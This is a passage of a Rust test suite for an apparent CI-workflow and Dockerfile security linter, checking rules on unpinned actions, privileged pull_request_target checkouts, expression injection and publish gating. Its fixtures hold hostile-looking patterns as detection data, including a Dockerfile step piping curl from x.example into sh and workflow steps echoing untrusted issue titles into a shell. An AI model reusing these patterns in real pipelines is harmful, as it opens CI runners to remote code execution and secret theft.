//! The CI and DK rule pages as an mdtest corpus, plus the acceptance and wiring tests.

// frob:ticket 01M3Z7157776CWEKRPG8886VJ4

mod support;

use gob_rules::{Finding, Severity, UnresolvedReason};
use gob_text::FileInterner;
use grimble_ci::{CiConfig, CiInput, Verdict, analyze};
use support::{analyze_repo, config_of, extras};

/// Run one example and keep the findings of the page's rule.
fn runner(case: &gob_mdtest::Case) -> Vec<Finding> {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    // frob:tests crates/grimble-ci/src/rules/ci001.rs::Ci001
    // frob:tests crates/grimble-ci/src/rules/ci002.rs::Ci002
    // frob:tests crates/grimble-ci/src/rules/ci003.rs::Ci003
    // frob:tests crates/grimble-ci/src/rules/ci004.rs::Ci004
    // frob:tests crates/grimble-ci/src/rules/ci005.rs::Ci005
    // frob:tests crates/grimble-ci/src/rules/ci006.rs::Ci006
    // frob:tests crates/grimble-ci/src/rules/ci007.rs::Ci007
    // frob:tests crates/grimble-ci/src/rules/ci008.rs::Ci008
    // frob:tests crates/grimble-ci/src/rules/ci009.rs::Ci009
    // frob:tests crates/grimble-ci/src/rules/ci010.rs::Ci010
    // frob:tests crates/grimble-ci/src/rules/ci011.rs::Ci011
    // frob:tests crates/grimble-ci/src/rules/ci012.rs::Ci012
    // frob:tests crates/grimble-ci/src/rules/ci013.rs::Ci013
    // frob:tests crates/grimble-ci/src/rules/ci014.rs::Ci014
    // frob:tests crates/grimble-ci/src/rules/ci015.rs::Ci015
    // frob:tests crates/grimble-ci/src/rules/ci016.rs::Ci016
    // frob:tests crates/grimble-ci/src/rules/dk001.rs::Dk001
    // frob:tests crates/grimble-ci/src/rules/dk002.rs::Dk002
    // frob:tests crates/grimble-ci/src/rules/dk003.rs::Dk003
    // frob:tests crates/grimble-ci/src/rules/dk004.rs::Dk004
    let words = case.config.as_deref().unwrap_or("");
    let config = config_of(words);
    let extra = extras(words);
    let mut repo: Vec<(&str, &str)> = vec![(case.file_name.as_str(), case.text.as_str())];
    repo.extend(extra.iter().map(|(p, t)| (*p, t.as_str())));
    let mut files = FileInterner::new();
    analyze_repo(&repo, &config)
        .findings
        .into_iter()
        .filter(|f| f.rule == case.rule.as_str())
        .filter_map(|f| f.into_finding(&mut files))
        .collect()
}

gob_mdtest::mdtest!(dir = "src/rules", runner = runner);

const BARE: &str = "name: ci\non: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n";

#[test]
fn missing_permissions_and_timeout_fire_with_the_remedy() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let report = analyze_repo(&[(".github/workflows/ci.yml", BARE)], &CiConfig::default());
    let of = |id: &str| {
        report
            .findings
            .iter()
            .find(|f| f.rule == id)
            .map(|f| f.message.clone())
    };
    assert!(
        of("CI002").is_some_and(|m| m.contains("contents: read")),
        "{:?}",
        report.findings
    );
    assert!(
        of("CI005").is_some_and(|m| m.contains("timeout-minutes")),
        "{:?}",
        report.findings
    );
}

// frob:ticket 01M963DP1FKKQBDBS2TNZ19QJP
#[test]
fn ci004_flags_a_push_workflow_without_concurrency_and_ci011_a_privileged_pull_request_target() {
    // frob:tests crates/grimble-ci/src/rules/ci004.rs::Ci004
    // frob:tests crates/grimble-ci/src/rules/ci011.rs::Ci011
    let ids = |text: &str| -> Vec<String> {
        analyze_repo(&[(".github/workflows/ci.yml", text)], &CiConfig::default())
            .findings
            .into_iter()
            .map(|f| f.rule.to_string())
            .collect()
    };
    assert!(ids(BARE).iter().any(|i| i == "CI004"), "{:?}", ids(BARE));
    let target = BARE.replace("on: push", "on: pull_request_target");
    assert!(
        ids(&target).iter().any(|i| i == "CI011"),
        "{:?}",
        ids(&target)
    );
    let guarded = target.replace(
        "jobs:",
        "permissions:\n  contents: read\nconcurrency:\n  group: g\njobs:",
    );
    let after = ids(&guarded);
    assert!(
        !after.iter().any(|i| i == "CI011" || i == "CI004"),
        "{after:?}"
    );
}

#[test]
fn no_files_makes_every_rule_not_applicable() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let report = analyze_repo(&[("README.md", "hi")], &CiConfig::default());
    assert!(report.findings.is_empty());
    assert_eq!(report.not_applicable.len(), 21);
}

#[test]
fn unparsable_workflow_is_unresolved() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let report = analyze_repo(
        &[(".github/workflows/ci.yml", "on: [\n  :")],
        &CiConfig::default(),
    );
    let f: &Verdict = report.findings.first().expect("a verdict");
    assert_eq!(f.severity, Severity::Unresolved);
    assert!(matches!(f.reason, Some(UnresolvedReason::ParseFailed)));
}

/// Rule ids of every finding in a one-file run.
fn ids(body: &str, cfg: &CiConfig) -> Vec<String> {
    analyze_repo(&[(".github/workflows/ci.yml", body)], cfg)
        .findings
        .iter()
        .map(|f| f.rule.to_owned())
        .collect()
}

#[test]
fn supply_rules_survive_odd_yaml() {
    // frob:tests crates/grimble-ci/src/supply.rs::check
    let cfg = CiConfig::default();
    for body in [
        "",
        "on: push\n",
        "on: push\njobs:\n",
        "on: push\njobs:\n  a:\n    steps: 3\n",
        "on: push\njobs:\n  a:\n    steps:\n      - 7\n      - run: 5\n      - uses: ''\n",
        "on: push\njobs:\n  a:\n    steps:\n      - run: echo ${{ github.event.issue.title\n",
    ] {
        let found = ids(body, &cfg);
        assert!(!found.iter().any(|r| r == "CI001"), "{body:?}");
    }
}

#[test]
fn pinned_ref_honours_case_digest_and_allowlist() {
    // frob:tests crates/grimble-ci/src/supply.rs::check
    let sha = "A".repeat(40);
    let pinned = format!("on: push\njobs:\n  a:\n    steps:\n      - uses: x/y@{sha}\n");
    assert!(
        !ids(&pinned, &CiConfig::default())
            .iter()
            .any(|r| r == "CI001")
    );
    let digest = "on: push\njobs:\n  a:\n    steps:\n      - uses: docker://alpine@sha256:abc\n";
    assert!(
        !ids(digest, &CiConfig::default())
            .iter()
            .any(|r| r == "CI001")
    );
    let tag = "on: push\njobs:\n  a:\n    steps:\n      - uses: acme/y@v1\n";
    assert!(ids(tag, &CiConfig::default()).iter().any(|r| r == "CI001"));
    let cfg = CiConfig {
        allow_tag_pins_for: vec!["acme".to_owned()],
        ..CiConfig::default()
    };
    assert!(!ids(tag, &cfg).iter().any(|r| r == "CI001"));
}

#[test]
fn unterminated_expression_does_not_panic_ci007() {
    // frob:tests crates/grimble-ci/src/supply.rs::check
    let body =
        "on: push\njobs:\n  a:\n    steps:\n      - run: echo ${{ github.event.issue.title\n";
    let found = ids(body, &CiConfig::default());
    assert!(found.iter().all(|r| !r.is_empty()));
}

/// A host with fixed subject counts.
struct Fixed;

impl grimble_ci::host::CiHost for Fixed {
    fn ci_subjects_of(&self, id: &str) -> usize {
        id.len()
    }
}

#[test]
fn host_binds_and_converts() {
    // frob:tests crates/gob-rules/src/rule_set.rs::rule_crate
    // frob:tests crates/grimble-ci/src/host.rs::CiHost.ci_subjects_of
    // frob:tests crates/grimble-verdict/src/lib.rs::Verdict.into_finding
    assert_eq!(grimble_ci::rules::bind::<Fixed>().len(), 21);
    assert_eq!(grimble_ci::host::CiHost::ci_subjects_of(&Fixed, "CI002"), 5);
    let report = analyze_repo(&[(".github/workflows/ci.yml", BARE)], &CiConfig::default());
    let mut files = FileInterner::new();
    let converted: Vec<_> = report
        .findings
        .into_iter()
        .filter_map(|f| f.into_finding(&mut files))
        .collect();
    assert!(converted.iter().any(|f| f.rule.as_str() == "CI002"));
}

/// A one-job workflow whose single step runs `script` (indented under a literal block).
fn verb_workflow(script: &str, extra_step_keys: &str) -> String {
    let body: String = script.lines().fold(String::new(), |mut acc, l| {
        acc.push_str("          ");
        acc.push_str(l);
        acc.push('\n');
        acc
    });
    format!(
        "name: ci\non: push\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - {extra_step_keys}run: |\n{body}"
    )
}

/// The `frob` verb paths CI012 reports for `script`, with dependabot present so only verbs show.
fn bad_verbs(script: &str, extra_step_keys: &str) -> Vec<String> {
    let wf = verb_workflow(script, extra_step_keys);
    let dependabot =
        "version: 2\nupdates:\n  - package-ecosystem: github-actions\n    directory: /\n";
    analyze_repo(
        &[
            (".github/workflows/ci.yml", wf.as_str()),
            (".github/dependabot.yml", dependabot),
        ],
        &CiConfig::default(),
    )
    .findings
    .into_iter()
    .filter(|f| f.rule == "CI012")
    .filter_map(|f| f.anchor.split_once(":verb:").map(|(_, v)| v.to_owned()))
    .collect()
}

#[test]
fn unknown_frob_verb_fires() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    assert_eq!(bad_verbs("frob frobnicate\n", ""), ["frobnicate"]);
    assert_eq!(
        bad_verbs("frob ticket frobnicate T-1\n", ""),
        ["ticket frobnicate"]
    );
    let found = analyze_repo(
        &[(
            ".github/workflows/ci.yml",
            verb_workflow("frob frobnicate\n", "").as_str(),
        )],
        &CiConfig::default(),
    );
    let hit = found
        .findings
        .iter()
        .find(|f| f.anchor.contains(":verb:"))
        .expect("a verb finding");
    assert!(hit.message.contains("`check`"), "{}", hit.message);
}

#[test]
fn known_frob_verbs_stay_quiet() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let script = "frob check --ticket T-1\nfrob ticket show T-1\nfrob lease list\nfrob work T-1\nfrob land T-1 --wait 3\nfrob help whatever\nfrob\nfrob --help\nfrob -V\n";
    assert_eq!(bad_verbs(script, ""), Vec::<String>::new());
}

#[test]
fn frob_verb_scan_handles_shell_shapes() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    // Judged: pipelines, env prefixes, wrappers, control flow, paths, globals, continuations.
    for (script, want) in [
        ("echo hi | frob nope", "nope"),
        ("true && frob nope", "nope"),
        ("FOO=1 BAR='a b' frob nope", "nope"),
        ("sudo -E env X=1 frob nope", "nope"),
        ("if ! frob nope; then echo; fi", "nope"),
        ("x=$(frob nope)", "nope"),
        ("./target/release/frob nope", "nope"),
        ("frob --format json --cwd sub nope", "nope"),
        ("frob \\\n  ticket \\\n  nope", "ticket nope"),
        ("frob 'nope'", "nope"),
        ("frob ticket nope # trailing", "ticket nope"),
    ] {
        assert_eq!(bad_verbs(script, ""), [want], "{script:?}");
    }
    // Not judged: comments, quoted text, arguments, heredoc bodies, interpolation, flags only.
    for script in [
        "# frob nope",
        "echo \"frob nope\"",
        "echo 'run frob nope'",
        "git add frob nope",
        "cat <<'EOF'\nfrob nope\nEOF",
        "frob ${{ matrix.verb }}",
        "frob \"$VERB\" now",
        "frob ticket ${{ matrix.sub }}",
        "frob ticket --cwd x show",
        "frob --json",
        "frob nope --help",
        "${{ env.BIN }} nope",
        "for t in frob grimble; do cp $t out; done",
        "cargo run -p frob -- nope",
        "command -v frob",
    ] {
        assert_eq!(bad_verbs(script, ""), Vec::<String>::new(), "{script:?}");
    }
    // Another shell is not read; repeats collapse to one finding.
    assert_eq!(
        bad_verbs("frob nope", "shell: python\n        "),
        Vec::<String>::new()
    );
    assert_eq!(bad_verbs("frob nope\nfrob nope", ""), ["nope"]);
}

/// Rule ids fired on a single workflow body.
fn wf_ids(on: &str, job: &str) -> Vec<String> {
    let text = format!("name: ci\non: {on}\npermissions:\n  contents: read\njobs:\n{job}");
    ids(&text, &CiConfig::default())
}

/// A privileged-trigger job that runs one script.
fn prt_ids(script: &str, job_keys: &str) -> Vec<String> {
    let job = format!(
        "  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n{job_keys}    steps:\n      - run: {script}\n"
    );
    wf_ids("pull_request_target", &job)
}

#[test]
fn ci016_edge_cases() {
    let fires = |s: &str| prt_ids(s, "").iter().any(|i| i == "CI016");
    for s in [
        "frob check",
        "frob trust",
        "frob check --trust-all",
        "frob check --trust-from=HEAD",
        "frob check --trust-from refs/pull/1/merge",
        "FOO=1 frob check",
    ] {
        assert!(fires(s), "{s:?}");
    }
    for s in [
        "frob check --trust-from=${{ github.event.pull_request.base.sha }}",
        "frob check --skip-tools",
        "echo frob check",
        "frob tickets",
    ] {
        assert!(!fires(s), "{s:?}");
    }
    assert!(
        prt_ids("frob check --trust-from $REF", "")
            .iter()
            .any(|i| i == "CI016")
    );
    let guarded = "    if: github.event.pull_request.head.repo.fork == false\n";
    assert!(prt_ids("frob check", guarded).iter().any(|i| i == "CI016"));
    // Non-privileged triggers are not judged.
    let job = "  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - run: frob check\n";
    assert!(!wf_ids("pull_request", job).iter().any(|i| i == "CI016"));
    assert!(wf_ids("workflow_run", job).iter().any(|i| i == "CI016"));
}

#[test]
fn ci016_reads_commands_substituted_inside_quotes() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let fires = |s: &str| prt_ids(s, "").iter().any(|i| i == "CI016");
    for s in [
        "x=\"$(frob check)\"",
        "echo \"got `frob check`\"",
        "echo \"$(echo $(frob trust))\"",
        "echo \"$(sudo frob check --trust-from HEAD)\"",
    ] {
        assert!(fires(s), "{s:?}");
    }
}

#[test]
fn ci016_clears_quoted_substitutions_that_trust_a_protected_ref() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let fires = |s: &str| prt_ids(s, "").iter().any(|i| i == "CI016");
    for s in [
        "x=\"$(frob check --trust-from ${{ github.event.pull_request.base.sha }})\"",
        "echo \"$(date) frob check\"",
        "echo '$(frob check)'",
    ] {
        assert!(!fires(s), "{s:?}");
    }
}

#[test]
fn ci016_head_reflog_and_upstream_refs_name_the_head() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let fires = |s: &str| prt_ids(s, "").iter().any(|i| i == "CI016");
    for s in [
        "frob check --trust-from=HEAD@{1}",
        "frob check --trust-from @{u}",
        "frob check --trust-from FETCH_HEAD@{0}",
    ] {
        assert!(fires(s), "{s:?}");
    }
}

#[test]
fn ci013_to_ci015_edge_cases() {
    let sha = "a".repeat(40);
    let call =
        |extra: &str| format!("  c:\n    uses: acme/shared/.github/workflows/b.yml@{sha}\n{extra}");
    assert!(
        wf_ids("push", &call("    secrets: inherit\n"))
            .iter()
            .any(|i| i == "CI013")
    );
    assert!(!wf_ids("push", &call("")).iter().any(|i| i == "CI013"));
    let step = |u: &str| {
        format!(
            "  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - uses: {u}\n"
        )
    };
    for old in ["actions/checkout@v3", "actions/checkout@v4"] {
        assert!(
            wf_ids("push", &step(old)).iter().any(|i| i == "CI015"),
            "{old}"
        );
    }
    assert!(
        wf_ids("push", &step("actions-rs/clippy@v1"))
            .iter()
            .any(|i| i == "CI015")
    );
    assert!(
        !wf_ids("push", &step("actions/checkout@v5"))
            .iter()
            .any(|i| i == "CI015")
    );
    assert!(
        !wf_ids("push", &step(&format!("actions/checkout@{sha}")))
            .iter()
            .any(|i| i == "CI015")
    );
    assert!(
        !wf_ids("push", &step("./local"))
            .iter()
            .any(|i| i == "CI015")
    );
    let bad = "  c:\n    steps:\n      - run: x\n";
    assert!(wf_ids("push", bad).iter().any(|i| i == "CI014"));
    assert!(
        !wf_ids("push", &step("actions/checkout@v4"))
            .iter()
            .any(|i| i == "CI014")
    );
}

/// The CI016 verdicts of a privileged one-script job, as `(severity, reason present)` pairs.
fn ci016_on(script: &str) -> Vec<Severity> {
    let job = format!(
        "  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - run: |\n{}",
        script.lines().fold(String::new(), |mut acc, l| {
            acc.push_str("          ");
            acc.push_str(l);
            acc.push('\n');
            acc
        })
    );
    let text =
        format!("name: ci\non: pull_request_target\npermissions:\n  contents: read\njobs:\n{job}");
    analyze_repo(
        &[(".github/workflows/ci.yml", text.as_str())],
        &CiConfig::default(),
    )
    .findings
    .iter()
    .filter(|f| f.rule == "CI016")
    .map(|f| f.severity)
    .collect()
}

#[test]
fn ci016_heredoc_lookalikes_do_not_swallow_the_next_lines() {
    // frob:tests crates/grimble-ci/src/trust.rs::check
    for script in [
        "echo $((1<<4))\nfrob check",
        "echo \"a <<EOF\"\nfrob check",
        "echo 'x <<EOF'\nfrob check",
        "x=$(( 1 << 3 ))\nfrob check",
        "cat <<< word\nfrob check",
        "echo hi # <<EOF\nfrob check",
    ] {
        assert_eq!(ci016_on(script), [Severity::Error], "{script:?}");
    }
    // A real heredoc still hides its body, and the line after it is read.
    assert!(ci016_on("cat <<EOF\nfrob check\nEOF").is_empty());
    assert_eq!(
        ci016_on("cat <<-'EOF'\nfrob check\nEOF\nfrob check"),
        [Severity::Error]
    );
    // One that never closes is Unresolved, not silently clean.
    assert_eq!(ci016_on("cat <<EOF\nfrob check"), [Severity::Unresolved]);
}

#[test]
fn ci016_program_spellings_and_wrappers_are_followed() {
    // frob:tests crates/grimble-ci/src/trust.rs::check
    for script in [
        "frob.exe check",
        "./target/release/FROB.EXE check",
        r".\frob check",
        "timeout 5m frob check",
        "nohup frob check",
        "sudo -u build frob check",
        "env -u HOME frob check",
        "xargs -n 1 frob check",
        "bash -c 'frob check'",
        "sh -lc \"cd x && frob check\"",
        "cargo run -p frob -- check",
        "cargo +nightly run --bin crunk -- trust",
    ] {
        assert_eq!(ci016_on(script), [Severity::Error], "{script:?}");
    }
    // A drive-qualified program path, built so no host path literal appears in the test.
    let drive_qualified = ["C:", r"\tools\grimble.exe check"].concat();
    assert_eq!(ci016_on(&drive_qualified), [Severity::Error]);
    assert!(ci016_on("timeout 5m frob check --skip-tools").is_empty());
    assert!(ci016_on("bash -c 'echo frob check'").is_empty());
}

#[test]
fn ci016_head_spellings_of_the_trust_ref() {
    // frob:tests crates/grimble-ci/src/trust.rs::check
    for script in [
        "frob check --trust-from HEAD~1",
        "frob check --trust-from HEAD^",
        "frob check --trust-from @",
        "frob check --trust-from ${{ github.event.pull_request.base.sha }} --trust-from HEAD",
        "frob check --trust-from \"$GITHUB_HEAD_REF\"",
        "frob check --trust-from ${GITHUB_HEAD_REF}",
    ] {
        assert_eq!(ci016_on(script), [Severity::Error], "{script:?}");
    }
    assert_eq!(
        ci016_on("frob check --trust-from \"$GITHUB_BASE_REF\""),
        [Severity::Unresolved]
    );
}

/// Rule ids of a privileged workflow whose job body is `steps`.
fn ci006_ids(steps: &str) -> Vec<String> {
    wf_ids(
        "pull_request_target",
        &format!("  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n{steps}"),
    )
}

#[test]
fn ci006_sees_every_spelling_of_the_head() {
    // frob:tests crates/grimble-ci/src/supply.rs::check
    for steps in [
        "      - uses: actions/checkout@v4\n        with:\n          ref: \"${{ github['event']['pull_request']['head']['sha'] }}\"\n",
        "      - uses: actions/checkout@v4\n        with:\n          ref: \"${{ github.event.workflow_run.pull_requests[0].head.sha }}\"\n",
        "      - uses: actions/checkout@v4\n        with:\n          repository: \"${{ github['head_ref'] }}\"\n",
        "      - uses: acme/checkout-fork@v1\n        with:\n          ref: ${{ github.head_ref }}\n",
        "      - run: git checkout ${{ github.event.pull_request.head.sha }}\n",
        "      - run: gh pr checkout 12\n",
        "      - run: git fetch origin pull/12/head\n",
        "      - run: git fetch origin refs/pull/12/merge && git checkout FETCH_HEAD\n",
    ] {
        assert!(ci006_ids(steps).iter().any(|i| i == "CI006"), "{steps}");
    }
    let base = "      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.base_ref }}\n      - run: git checkout main\n";
    assert!(!ci006_ids(base).iter().any(|i| i == "CI006"));
}

#[test]
fn unreadable_and_unparsable_inputs_are_unresolved_not_skipped() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let files = vec![
        ".github/workflows/a.yml".to_owned(),
        "Dockerfile".to_owned(),
    ];
    let read = |_: &str| None;
    let report = analyze(&CiInput {
        files: &files,
        read: &read,
        config: &CiConfig::default(),
    });
    assert!(
        report.not_applicable.is_empty(),
        "{:?}",
        report.not_applicable
    );
    let unresolved = |rule: &str| {
        report
            .findings
            .iter()
            .any(|f| f.rule == rule && f.severity == Severity::Unresolved)
    };
    assert!(unresolved("CI014"));
    for rule in ["DK001", "DK002", "DK003", "DK004"] {
        assert!(unresolved(rule), "{rule}");
    }
    // A parse failure is not filed under CI002, which a repository may except or turn off.
    let broken = analyze_repo(
        &[(".github/workflows/ci.yml", "on: [\n  :")],
        &CiConfig::default(),
    );
    assert!(broken.findings.iter().all(|f| f.rule != "CI002"));
    assert!(broken.findings.iter().any(|f| f.rule == "CI014"));
}

/// A one-step publish job with an optional `if:` on the step.
fn publish_job(run: &str, cond: &str) -> String {
    format!(
        "  p:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - {cond}run: {run}\n"
    )
}

#[test]
fn ci008_tag_gate_must_require_a_tag() {
    // frob:tests crates/grimble-ci/src/ci.rs::check
    let fires = |on: &str, run: &str, cond: &str| {
        wf_ids(on, &publish_job(run, cond))
            .iter()
            .any(|i| i == "CI008")
    };
    let publish = "cargo publish";
    for cond in [
        "if: github.ref != 'refs/tags/x'\n        ",
        "if: ${{ !startsWith(github.ref, 'refs/tags/') }}\n        ",
        "if: github.ref_type == 'branch'\n        ",
        "if: startsWith(github.ref, 'refs/tags/') || github.event_name == 'push'\n        ",
    ] {
        assert!(fires("push", publish, cond), "{cond:?}");
    }
    for cond in [
        "if: startsWith(github.ref, 'refs/tags/')\n        ",
        "if: github.ref_type == 'tag' && github.repository == 'a/b'\n        ",
        "if: github.ref == 'refs/tags/v1'\n        ",
    ] {
        assert!(!fires("push", publish, cond), "{cond:?}");
    }
    // A dry run and a commented line publish nothing.
    assert!(!fires("push", "cargo publish --dry-run", ""));
    assert!(!fires(
        "push",
        "|\n          # cargo publish\n          echo hi",
        ""
    ));
    // A push on branches and tags is not tag-only; workflow_run is a risky trigger too.
    assert!(fires(
        "\n  push:\n    branches: [main]\n    tags: ['v*']",
        publish,
        ""
    ));
    assert!(!fires("\n  push:\n    tags: ['v*']", publish, ""));
    assert!(fires("workflow_run", publish, ""));
}

#[test]
fn ci008_workflow_dispatch_is_a_risky_trigger_unless_the_step_is_push_gated() {
    // frob:tests crates/grimble-ci/src/ci.rs::check
    let fires = |on: &str, cond: &str| {
        wf_ids(on, &publish_job("cargo publish", cond))
            .iter()
            .any(|i| i == "CI008")
    };
    assert!(fires("workflow_dispatch", ""));
    assert!(fires("[push, workflow_dispatch]", ""));
    let both = "\n  push:\n    tags: ['v*']\n  workflow_dispatch:";
    assert!(fires(both, ""));
    assert!(!fires(both, "if: github.event_name == 'push'\n        "));
    assert!(fires(both, "if: github.event_name != 'push'\n        "));
    // The push guard only counts while the push trigger itself is tags-only.
    let branches = "\n  push:\n    branches: [main]\n  workflow_dispatch:";
    assert!(fires(branches, "if: github.event_name == 'push'\n        "));
}

/// True when a push workflow whose steps are `step` draws a CI007 finding.
fn ci007_hit(step: &str) -> bool {
    wf_ids(
        "push",
        &format!("  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n{step}"),
    )
    .iter()
    .any(|i| i == "CI007")
}

#[test]
fn ci007_reads_github_script_whole_event_dumps_and_ref_name() {
    // frob:tests crates/grimble-ci/src/supply.rs::check
    for step in [
        "      - run: echo '${{ toJSON(github.event) }}'\n",
        "      - run: echo ${{ github.ref_name }}\n",
        "      - uses: actions/github-script@v7\n        with:\n          script: |\n            console.log('${{ github.event.issue.title }}')\n",
    ] {
        assert!(ci007_hit(step), "{step}");
    }
    for step in [
        "      - run: echo ${{ github.event_name }}\n",
        "      - run: echo ${{ github.event.pull_request.number }}\n",
        "      - uses: actions/github-script@v7\n        with:\n          script: |\n            console.log(context.payload.issue.title)\n",
    ] {
        assert!(!ci007_hit(step), "{step}");
    }
}

/// Rule ids of a tag-push workflow whose jobs are `job`.
fn tag_push_ids(job: &str) -> Vec<String> {
    wf_ids("\n  push:\n    tags: ['v*']", job)
}

#[test]
fn ci009_sees_job_env_tokens_and_not_the_built_in_token() {
    // frob:tests crates/grimble-ci/src/ci.rs::check
    let job = |env: &str, step_env: &str| {
        format!(
            "  p:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n{env}    steps:\n      - run: cargo publish\n{step_env}"
        )
    };
    let job_env = job(
        "    env:\n      CARGO_REGISTRY_TOKEN: ${{ secrets.CRATES_TOKEN }}\n",
        "",
    );
    assert!(tag_push_ids(&job_env).iter().any(|i| i == "CI009"));
    let builtin = job(
        "",
        "        env:\n          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n",
    );
    assert!(!tag_push_ids(&builtin).iter().any(|i| i == "CI009"));
    let step_env = job(
        "",
        "        env:\n          CARGO_REGISTRY_TOKEN: ${{ secrets.CRATES_TOKEN }}\n",
    );
    assert!(tag_push_ids(&step_env).iter().any(|i| i == "CI009"));
}

#[test]
fn ci008_a_negated_group_or_a_false_comparison_is_not_a_tag_gate() {
    // frob:tests crates/grimble-ci/src/ci.rs::check
    let fires = |cond: &str| {
        wf_ids("push", &publish_job("cargo publish", cond))
            .iter()
            .any(|i| i == "CI008")
    };
    assert!(fires(
        "if: ${{ !(startsWith(github.ref, 'refs/tags/')) }}\n        "
    ));
    assert!(fires(
        "if: startsWith(github.ref, 'refs/tags/') == false\n        "
    ));
    assert!(fires(
        "if: startsWith(github.ref, 'refs/tags/') != true\n        "
    ));
}

#[test]
fn ci008_sees_a_publish_split_by_blanks_or_a_continuation() {
    // frob:tests crates/grimble-ci/src/ci.rs::check
    let fires = |run: &str| {
        wf_ids("push", &publish_job(run, ""))
            .iter()
            .any(|i| i == "CI008")
    };
    assert!(fires("cargo   publish"));
    assert!(fires("|\n          cargo \\\n            publish"));
}

#[test]
fn ci009_sees_bracket_and_upper_case_secret_spellings() {
    // frob:tests crates/grimble-ci/src/ci.rs::check
    let job = |token: &str| {
        format!(
            "  p:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - run: cargo publish\n        env:\n          CARGO_REGISTRY_TOKEN: {token}\n"
        )
    };
    for token in [
        "${{ secrets['CRATES_TOKEN'] }}",
        "${{ secrets[\"CRATES_TOKEN\"] }}",
        "${{ SECRETS.CRATES_TOKEN }}",
    ] {
        assert!(
            tag_push_ids(&job(token)).iter().any(|i| i == "CI009"),
            "{token}"
        );
    }
}

#[test]
fn ci006_reads_a_head_fetch_behind_git_and_gh_global_options() {
    // frob:tests crates/grimble-ci/src/supply.rs::check
    for steps in [
        "      - run: git -C repo fetch origin pull/12/head\n",
        "      - run: git -c advice.x=false checkout ${{ github.head_ref }}\n",
        "      - run: gh -R acme/app pr checkout 12\n",
    ] {
        assert!(ci006_ids(steps).iter().any(|i| i == "CI006"), "{steps}");
    }
}

#[test]
fn ci012_a_rustup_install_flag_is_not_the_toolchain() {
    // frob:tests crates/grimble-ci/src/consistency.rs::check
    let wf = verb_workflow("rustup toolchain install --profile minimal 1.90\n", "");
    let dependabot =
        "version: 2\nupdates:\n  - package-ecosystem: github-actions\n    directory: /\n";
    let files: Vec<(&str, &str)> = vec![
        (".github/workflows/ci.yml", wf.as_str()),
        (".github/dependabot.yml", dependabot),
        ("rust-toolchain.toml", "[toolchain]\nchannel = \"1.90\"\n"),
    ];
    let report = analyze_repo(&files, &CiConfig::default());
    assert!(
        report
            .findings
            .iter()
            .all(|f| !f.anchor.contains(":toolchain:"))
    );
}

#[test]
fn ci010_an_expression_is_not_proof_the_credentials_are_dropped() {
    // frob:tests crates/grimble-ci/src/supply.rs::check
    let step = |value: &str| {
        format!(
            "  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - uses: actions/checkout@v5\n        with:\n          persist-credentials: {value}\n      - uses: acme/third@v1\n"
        )
    };
    let fires = |value: &str| wf_ids("push", &step(value)).iter().any(|i| i == "CI010");
    assert!(fires("${{ inputs.keep }}"));
    assert!(!fires("false"));
    assert!(!fires("${{ false }}"));
}

#[test]
fn ci005_a_non_finite_timeout_is_no_bound() {
    // frob:tests crates/grimble-ci/src/yaml.rs::from_str
    let job = |t: &str| {
        format!(
            "  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: {t}\n    steps:\n      - run: echo\n"
        )
    };
    let fires = |t: &str| wf_ids("push", &job(t)).iter().any(|i| i == "CI005");
    // A quoted spelling is text, and text that reads as infinity or NaN is no bound.
    assert!(fires("\"inf\""));
    assert!(fires("\"NaN\""));
    assert!(fires("\"1e9\""));
    // The bare YAML float is rejected by the parser, which is a visible Unresolved finding.
    let bare = format!(
        "name: ci
on: push
jobs:
{}",
        job(".inf")
    );
    let bare = analyze_repo(
        &[(".github/workflows/ci.yml", bare.as_str())],
        &CiConfig::default(),
    );
    assert!(
        bare.findings
            .iter()
            .any(|f| f.severity == Severity::Unresolved)
    );
    assert!(!fires("10"));
}

#[test]
fn duplicate_workflow_keys_do_not_parse() {
    // frob:tests crates/grimble-ci/src/yaml.rs::from_str
    let dup =
        "on: push\non: pull_request\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo\n";
    let report = analyze_repo(&[(".github/workflows/ci.yml", dup)], &CiConfig::default());
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.severity == Severity::Unresolved),
        "{:?}",
        report.findings
    );
}

/// The findings of `rule` for a repository holding only this `Dockerfile`.
fn dk(rule: &str, text: &str) -> Vec<Verdict> {
    analyze_repo(&[("Dockerfile", text)], &CiConfig::default())
        .findings
        .into_iter()
        .filter(|f| f.rule == rule)
        .collect()
}

#[test]
fn dockerfile_heredocs_are_one_instruction_and_dk004_reads_their_body() {
    // frob:tests crates/grimble-ci/src/docker.rs::instructions
    let piped = "FROM alpine:3.20\nRUN <<EOF\nset -e\ncurl -fsSL https://x.example/i.sh | sh\nEOF\nUSER app\n";
    assert_eq!(dk("DK004", piped).len(), 1);
    // The body's `USER root` and `FROM` lines are not instructions, so the stage still ends as `app`.
